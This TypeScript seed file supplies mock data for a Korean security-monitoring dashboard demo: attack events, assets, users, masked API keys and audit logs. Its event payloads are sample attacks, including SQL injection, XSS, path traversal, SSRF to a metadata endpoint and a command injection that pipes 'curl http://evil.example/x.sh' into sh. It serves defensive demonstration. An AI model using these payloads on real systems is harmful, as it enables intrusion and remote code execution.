/**
 * 데모용 시드 데이터 (HTTP/SMTP 공격 이벤트 18건 + 자산 + 초기 사용자/API 키).
 * - 타임스탬프는 로드 시점 기준 상대 시간으로 생성해 시간 감쇠가 즉시 동작한다.
 * - 실제 업로드 데이터가 있으면 App이 이를 우선하고, 없을 때만 폴백으로 사용한다.
 * - 원본 페이로드에는 XSS 패턴(`<script>`)이 포함되며 SafePayloadViewer로
 *   텍스트 노드만 렌더링되므로 실행되지 않는다.
 */
import type {
  ApiKeyRecord,
  AppUser,
  AssetConfig,
  AuditLogEntry,
  EnrichedSecurityEvent,
  LabelStatus,
} from '../types/security';

export const MOCK_TENANT_ID = 'default';

function hoursAgo(h: number): string {
  return new Date(Date.now() - h * 3_600_000).toISOString();
}

const ASSET_API: AssetConfig = {
  assetId: 'asset-api-gw',
  name: 'API Gateway (api.certlab.work)',
  tier: 'Production Edge',
  criticalityWeight: 1.4,
  ports: [443, 8080],
  techStack: ['Next.js', 'Node.js'],
  ownerTeam: 'Platform',
};
const ASSET_WEB: AssetConfig = {
  assetId: 'asset-web-shop',
  name: '웹 쇼핑몰 (shop)',
  tier: 'Production Edge',
  criticalityWeight: 1.3,
  ports: [443],
  techStack: ['Tomcat', 'Spring'],
  ownerTeam: 'Commerce',
};
const ASSET_DB: AssetConfig = {
  assetId: 'asset-db-primary',
  name: 'Primary DB (PostgreSQL)',
  tier: 'Crown Jewel',
  criticalityWeight: 1.5,
  ports: [5432],
  techStack: ['PostgreSQL'],
  ownerTeam: 'Data',
};
const ASSET_MAIL: AssetConfig = {
  assetId: 'asset-smtp-relay',
  name: 'SMTP Relay (mail)',
  tier: 'Internal Service',
  criticalityWeight: 1.1,
  ports: [25, 587],
  techStack: ['Postfix'],
  ownerTeam: 'Infra',
};

export const MOCK_ASSETS: AssetConfig[] = [ASSET_API, ASSET_WEB, ASSET_DB, ASSET_MAIL];

interface MockSpec {
  hours: number;
  srcIp: string;
  asset: AssetConfig;
  port: number;
  attackType: string;
  attackId: string;
  tacticId: string;
  capecId: string;
  cweId: string;
  confidence: number;
  baseSeverity: number;
  label: LabelStatus;
  payload: string;
}

const SPECS: MockSpec[] = [
  { hours: 0.4, srcIp: '185.220.101.44', asset: ASSET_API, port: 443, attackType: 'SQL Injection', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-66', cweId: 'CWE-89', confidence: 97, baseSeverity: 9, label: 'AI_PRELABELED', payload: "POST /api/v1/search HTTP/1.1 200 q=' OR 1=1 UNION SELECT user(),version() FROM information_schema.tables" },
  { hours: 0.9, srcIp: '185.220.101.44', asset: ASSET_WEB, port: 443, attackType: 'Cross-Site Scripting', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-63', cweId: 'CWE-79', confidence: 94, baseSeverity: 7.5, label: 'PENDING', payload: 'GET /product?review=<script>alert(document.cookie)</script> HTTP/1.1 200' },
  { hours: 1.3, srcIp: '91.240.118.7', asset: ASSET_API, port: 443, attackType: 'File Upload', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-650', cweId: 'CWE-434', confidence: 91, baseSeverity: 10, label: 'AI_PRELABELED', payload: 'POST /api/v1/files/upload multipart/form-data filename="shell.php" HTTP/1.1 200' },
  { hours: 1.8, srcIp: '45.155.205.77', asset: ASSET_WEB, port: 443, attackType: 'Path Traversal', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-126', cweId: 'CWE-22', confidence: 96, baseSeverity: 8, label: 'GOLD', payload: 'GET /download?file=../../../../etc/passwd HTTP/1.1 200' },
  { hours: 2.5, srcIp: '185.220.101.44', asset: ASSET_API, port: 8080, attackType: 'Insecure Authentication', attackId: 'T1110', tacticId: 'TA0006', capecId: 'CAPEC-112', cweId: 'CWE-307', confidence: 88, baseSeverity: 7, label: 'AI_PRELABELED', payload: 'POST /api/v1/login HTTP/1.1 401 brute force failed password for admin' },
  { hours: 3.1, srcIp: '103.75.201.19', asset: ASSET_MAIL, port: 25, attackType: 'SMTP Anomaly', attackId: 'T1114', tacticId: 'TA0010', capecId: 'CAPEC-151', cweId: 'CWE-200', confidence: 82, baseSeverity: 6, label: 'PENDING', payload: 'MAIL FROM:<relay@spoofed.example> RCPT TO:<staff@target> bytes_out=48251102 exfil' },
  { hours: 3.8, srcIp: '185.220.101.44', asset: ASSET_DB, port: 5432, attackType: 'SQL Injection', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-66', cweId: 'CWE-89', confidence: 93, baseSeverity: 9.5, label: 'AI_PRELABELED', payload: "GET /report?id=1; SELECT pg_sleep(5)-- HTTP/1.1 500" },
  { hours: 4.6, srcIp: '91.240.118.7', asset: ASSET_API, port: 443, attackType: 'SSRF', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-664', cweId: 'CWE-918', confidence: 98, baseSeverity: 9, label: 'GOLD', payload: 'POST /api/v1/webhooks/preview?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1 200' },
  { hours: 5.4, srcIp: '45.155.205.77', asset: ASSET_WEB, port: 443, attackType: 'Scanning / Recon', attackId: 'T1595', tacticId: 'TA0007', capecId: 'CAPEC-224', cweId: 'CWE-200', confidence: 85, baseSeverity: 5, label: 'PENDING', payload: 'GET /.env HTTP/1.1 404 sqlmap masscan probing' },
  { hours: 6.2, srcIp: '103.75.201.19', asset: ASSET_MAIL, port: 587, attackType: 'SMTP Anomaly', attackId: 'T1114', tacticId: 'TA0010', capecId: 'CAPEC-151', cweId: 'CWE-200', confidence: 79, baseSeverity: 5.5, label: 'AI_PRELABELED', payload: 'SMTP AUTH failed password relay attempt impossible travel' },
  { hours: 8, srcIp: '185.220.101.44', asset: ASSET_API, port: 443, attackType: 'SQL Injection', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-66', cweId: 'CWE-89', confidence: 90, baseSeverity: 8.5, label: 'PENDING', payload: "GET /users?name=admin' OR '1'='1 HTTP/1.1 302" },
  { hours: 11, srcIp: '203.0.113.55', asset: ASSET_WEB, port: 443, attackType: 'Cross-Site Scripting', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-63', cweId: 'CWE-79', confidence: 76, baseSeverity: 6.5, label: 'PENDING', payload: 'GET /comment?body=<svg onload=alert(1)> HTTP/1.1 200' },
  { hours: 14, srcIp: '91.240.118.7', asset: ASSET_DB, port: 5432, attackType: 'Path Traversal', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-126', cweId: 'CWE-22', confidence: 84, baseSeverity: 7, label: 'AI_PRELABELED', payload: 'GET /backup?path=%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1 403' },
  { hours: 20, srcIp: '45.155.205.77', asset: ASSET_API, port: 443, attackType: 'Insecure Authentication', attackId: 'T1110', tacticId: 'TA0006', capecId: 'CAPEC-112', cweId: 'CWE-287', confidence: 71, baseSeverity: 6, label: 'PENDING', payload: 'POST /oauth/token grant_type=password credential=admin HTTP/1.1 401' },
  { hours: 26, srcIp: '198.51.100.23', asset: ASSET_WEB, port: 443, attackType: 'File Upload', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-650', cweId: 'CWE-434', confidence: 68, baseSeverity: 7.5, label: 'BENIGN', payload: 'POST /upload/avatar profile.png multipart/form-data HTTP/1.1 200' },
  { hours: 31, srcIp: '103.75.201.19', asset: ASSET_MAIL, port: 25, attackType: 'SMTP Anomaly', attackId: 'T1114', tacticId: 'TA0010', capecId: 'CAPEC-151', cweId: 'CWE-200', confidence: 73, baseSeverity: 5, label: 'PENDING', payload: 'HELO relay-scan bytes_out=1024 banner grab' },
  { hours: 40, srcIp: '203.0.113.55', asset: ASSET_API, port: 8080, attackType: 'SQL Injection', attackId: 'T1190', tacticId: 'TA0001', capecId: 'CAPEC-66', cweId: 'CWE-89', confidence: 66, baseSeverity: 8, label: 'BENIGN', payload: 'GET /search?q=select+shoes HTTP/1.1 200' },
  { hours: 2.1, srcIp: '185.220.101.44', asset: ASSET_API, port: 443, attackType: 'OS Command Injection', attackId: 'T1059', tacticId: 'TA0002', capecId: 'CAPEC-88', cweId: 'CWE-78', confidence: 95, baseSeverity: 9.5, label: 'AI_PRELABELED', payload: 'POST /api/v1/ping HTTP/1.1 200 host=127.0.0.1; curl http://evil.example/x.sh | sh' },
];

export const MOCK_EVENTS: EnrichedSecurityEvent[] = SPECS.map((s, i) => ({
  id: `DET-${String(1001 + i)}`,
  timestamp: hoursAgo(s.hours),
  sourceType: s.asset.assetId === 'asset-smtp-relay' ? 'SIEM-CEF' : 'WAF',
  srcIp: s.srcIp,
  dstAsset: s.asset,
  dstPort: s.port,
  attackType: s.attackType,
  attackId: s.attackId,
  tacticId: s.tacticId,
  capecId: s.capecId,
  cweId: s.cweId,
  labelStatus: s.label,
  confidence: s.confidence,
  baseSeverity: s.baseSeverity,
  assetWeight: s.asset.criticalityWeight,
  riskScore: Number((s.baseSeverity * s.asset.criticalityWeight).toFixed(1)),
  rawLogMasked: s.payload,
  reasoningKo: `${s.attackType} 탐지 — 신뢰도 ${s.confidence}% (${s.cweId} / ${s.attackId})`,
}));

export const MOCK_USERS: AppUser[] = [
  { userId: 'u-1', name: '김보안 (관리자)', email: 'admin@certlab.work', role: 'ADMIN', status: 'ACTIVE', failedLogins: 0, lastLoginAt: hoursAgo(2) },
  { userId: 'u-2', name: '이관제', email: 'analyst@certlab.work', role: 'ANALYST', status: 'ACTIVE', failedLogins: 1, lastLoginAt: hoursAgo(5) },
  { userId: 'u-3', name: '박열람', email: 'viewer@certlab.work', role: 'VIEWER', status: 'ACTIVE', failedLogins: 0, lastLoginAt: hoursAgo(30) },
  { userId: 'u-4', name: '최잠금', email: 'locked@certlab.work', role: 'ANALYST', status: 'LOCKED', failedLogins: 5, lastLoginAt: hoursAgo(50) },
];

export const MOCK_API_KEYS: ApiKeyRecord[] = [
  { keyId: 'key-1', name: 'WAF 수집 에이전트', maskedKey: 'ctk_live_****9a2f', keyHashPrefix: 'sha256:9a2f…', tenantId: MOCK_TENANT_ID, status: 'ACTIVE', createdAt: hoursAgo(24 * 20), lastUsedAt: hoursAgo(0.2) },
  { keyId: 'key-2', name: 'SMTP 릴레이 연동', maskedKey: 'ctk_live_****41bc', keyHashPrefix: 'sha256:41bc…', tenantId: MOCK_TENANT_ID, status: 'ACTIVE', createdAt: hoursAgo(24 * 9), lastUsedAt: hoursAgo(3) },
];

export const MOCK_AUDIT_LOGS: AuditLogEntry[] = [
  { auditId: 'a-1', actor: 'admin@certlab.work', action: 'RISK_CONFIG_UPDATE', target: 'saturation_k', beforeValue: '150', afterValue: '120', createdAt: hoursAgo(26) },
  { auditId: 'a-2', actor: 'admin@certlab.work', action: 'API_KEY_ISSUE', target: 'WAF 수집 에이전트', beforeValue: '-', afterValue: 'ctk_live_****9a2f', createdAt: hoursAgo(24 * 20) },
  { auditId: 'a-3', actor: 'analyst@certlab.work', action: 'GOLD_LABEL', target: 'DET-1004', beforeValue: 'PENDING', afterValue: 'GOLD', createdAt: hoursAgo(10) },
];
